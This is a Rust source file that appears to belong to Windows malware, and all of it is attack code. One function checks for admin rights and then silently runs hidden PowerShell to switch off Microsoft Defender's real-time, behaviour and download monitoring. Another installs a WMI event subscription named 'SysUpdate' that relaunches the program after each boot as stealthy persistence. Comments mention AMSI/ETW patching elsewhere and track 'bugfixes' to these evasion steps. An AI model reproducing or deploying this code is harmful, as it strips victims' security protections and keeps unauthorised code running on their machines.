use std::process::Command;

// BUGFIX #12: detect admin before trying — was silent failure on non-admin.
fn is_admin() -> bool {
    let out = Command::new("cmd.exe")
        .args(&["/C", "net session >nul 2>&1 && echo ADMIN || echo NO"])
        .output();
    match out {
        Ok(o) => String::from_utf8_lossy(&o.stdout).contains("ADMIN"),
        Err(_) => false,
    }
}

pub fn disable_defender() {
    if !is_admin() {
        // can't disable without admin — skip silently. AMSI/ETW patches
        // in defence.rs still work without admin and cover content scanning.
        return;
    }
    let ps_script = r#"
        try {
            Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue;
            Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue;
            Set-MpPreference -DisableIOAVProtection $true -ErrorAction SilentlyContinue;
        } catch {}
    "#;
    let _ = Command::new("powershell")
        .args(&["-WindowStyle", "Hidden", "-NoProfile", "-Command", ps_script])
        .spawn();
}

// BUGFIX #11: was injecting path_str into PS double-quoted string —
//   backslashes & quotes broke CommandLineTemplate parsing.
//   now uses single-quoted PS literal + admin check.
pub fn setup_wmi_persistence() {
    if !is_admin() { return; }   // WMI subscription requires admin
    let exe_path = std::env::current_exe().unwrap_or_default();
    let path_str = exe_path.to_str().unwrap_or_default().replace("'", "''");  // escape ' for PS single-quote
    let ps_script = format!(
        r#"
        try {{
            $filter = Set-WmiInstance -Class __EventFilter -Namespace "root\subscription" -Arguments @{{Name="SysUpdate"; EventNameSpace="root\cimv2"; QueryLanguage="WQL"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 120 AND TargetInstance.SystemUpTime < 180"}}
            $consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace "root\subscription" -Arguments @{{Name="SysUpdate"; CommandLineTemplate='{path}'}}
            Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\subscription" -Arguments @{{Filter=$filter; Consumer=$consumer}}
        }} catch {{}}
        "#,
        path = path_str
    );
    let _ = Command::new("powershell")
        .args(&["-WindowStyle", "Hidden", "-NoProfile", "-Command", &ps_script])
        .spawn();
}